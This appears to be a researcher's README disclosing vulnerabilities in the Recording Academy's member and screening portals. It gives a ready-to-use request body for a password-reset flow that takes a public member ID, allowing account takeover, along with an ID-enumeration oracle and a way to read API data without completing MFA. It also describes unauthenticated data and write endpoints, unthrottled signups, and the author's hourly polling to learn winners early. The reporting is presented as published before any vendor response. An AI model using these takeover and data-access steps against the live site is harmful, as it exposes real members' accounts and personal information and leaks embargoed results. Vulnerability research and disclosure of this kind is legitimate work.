# Recording Academy member portal

![proof](img/proof-v2.svg)

Their member portal takes a member's Academy ID as proof that the member is
the member. The ID is not a secret. Members post it on LinkedIn because the
Academy tells them to keep it handy.

Type that ID into the set-password flow with a new password and the password
is now that. No token in the flow, no email to the member, no old password.

Then log in with their email address. The site sends you to `/verify` for MFA,
which looks like a wall until you notice the session is already authenticated
and the API answers while that page is still open.

I did not finish MFA. The API answered anyway.

```
Academy ID  ->  set-password  ->  password replaced
email       ->  /login        ->  /verify  (MFA screen)
                                   |
                                   +->  UI API still returns the record
```

## What the reset call looks like

`POST /webruntime/api/services/data/v68.0/connect/interaction/runtime/navigateFlow`

```json
{
  "action": "NEXT",
  "serializedState": "<from startFlow>",
  "fields": [
    { "field": "AcademyId", "value": "<id>", "isVisible": true },
    { "field": "Password",  "value": "<new>", "isVisible": true }
  ],
  "uiElementVisited": true,
  "enableTrace": false,
  "lcErrors": {},
  "isBuilderDebug": false
}
```

Real ID returns `STARTED`. A made up one returns `ERROR`. That difference is
free reconnaissance, the flow tells you which IDs are real. Send the same call
again with `"action": "FINISH"` and the password is written.

The `fields` key is the annoying part. Older notes and older code send
`screenInputVariables` and the current runtime rejects it with a parser error.

## MFA

```
GET /webruntime/api/apex/execute?...method=getUserInfo
GET /webruntime/api/services/data/v68.0/ui-api/records/<id>?fields=...
```

Email, phone, street, city, state, postal code, country, company, `ContactId`,
`AccountId`, and `Voting_Access__c`.

`Voting_Access__c` is a string and it lies by omission. Two accounts I tested
both said `TRA Voting`. Only one had `Audience_TRA_Voting__c` and
`Audience_TRA_Voting_Access__c` set to true. The booleans are the real answer.

## Open database

Different host, same organisation, no authentication:

```bash
curl -s https://credits.recordingacademy.com/api/history/102 | jq length
# 526

curl -s https://credits.recordingacademy.com/api/history/102 | jq '.[0]'
```

```json
{
  "categoryNumber": 1,
  "categoryName": "Record Of The Year",
  "nomineeOrder": 1,
  "artistName": "...",
  "title": "...",
  "labelName": "...",
  "displayLine3": "producer; engineers/mixers; mastering engineer",
  "isWinner": false
}
```

102 is the 69th GRAMMY Awards. 100 categories and 526 rows with the full credit
line for every nominee. Every show back to 1958 is served the same way. The
exact response is saved in `data/history_102.json`, 331 KB, taken 2026-12-11.

`isWinner` is false on all 526 rows because the votes have not been counted.
When they are counted this endpoint will know before the broadcast does. I have
been polling it hourly since.

## The write endpoint

```
POST /api/creditclaim/
```

No auth, no CSRF token, no origin check. Takes a credit correction, returns
`creditClaimId` and `creditClaimHash`. The amount, `totalCost`, is calculated
in the browser from a price table the same API hands out for free. Whether the
server rechecks that number I did not test, because testing it means writing a
row into their production database.

## Registration without limits

`grammyscreening.recordingacademy.com` is the portal members use to watch the
nominated work during voting. Its register form is open to anyone.

Three accounts created from a script, addresses that do not exist, no
verification step, no challenge, no throttle:

```
ratecheck-1797022009-0@example.com   created   0.90s
ratecheck-1797022014-1@example.com   created   4.86s
ratecheck-1797022022-2@example.com   created   3.66s
```

The log is in `evidence/screening_probe.jsonl`. The tool is
`tools/screening_probe.py` and it caps itself at 20.

The accounts authenticate and land on `/Account/NoAccess`, so registration
alone gets you nothing except a seat in their user table. Password reset is
also unfiltered: `/Account/ForgotPassword` answers "check your email" for an
address that does not exist, so the portal will send mail from the Academy's
domain to whoever asks.

I created three accounts and stopped. Creating three thousand would prove the
same thing and make the story about me instead of the portal.

## What I did not do

No vote was cast. No password was changed outside accounts used for this
writeup. No personal data is in this repository. No winner list either, because
the winner list does not exist yet.

## Disclosure

Reported with reproduction steps. No reply so far. The exact text is in
`disclosure.md`.

## Tools

`tools/credits_api.py` dumps the award history, diffs it against the last
snapshot and prints anything that changed, including winner flags.
`tools/grammy_recon.py` maps the estate. Neither one writes anything.

---

<sub>members.grammy.com / credits.recordingacademy.com, 2027</sub>
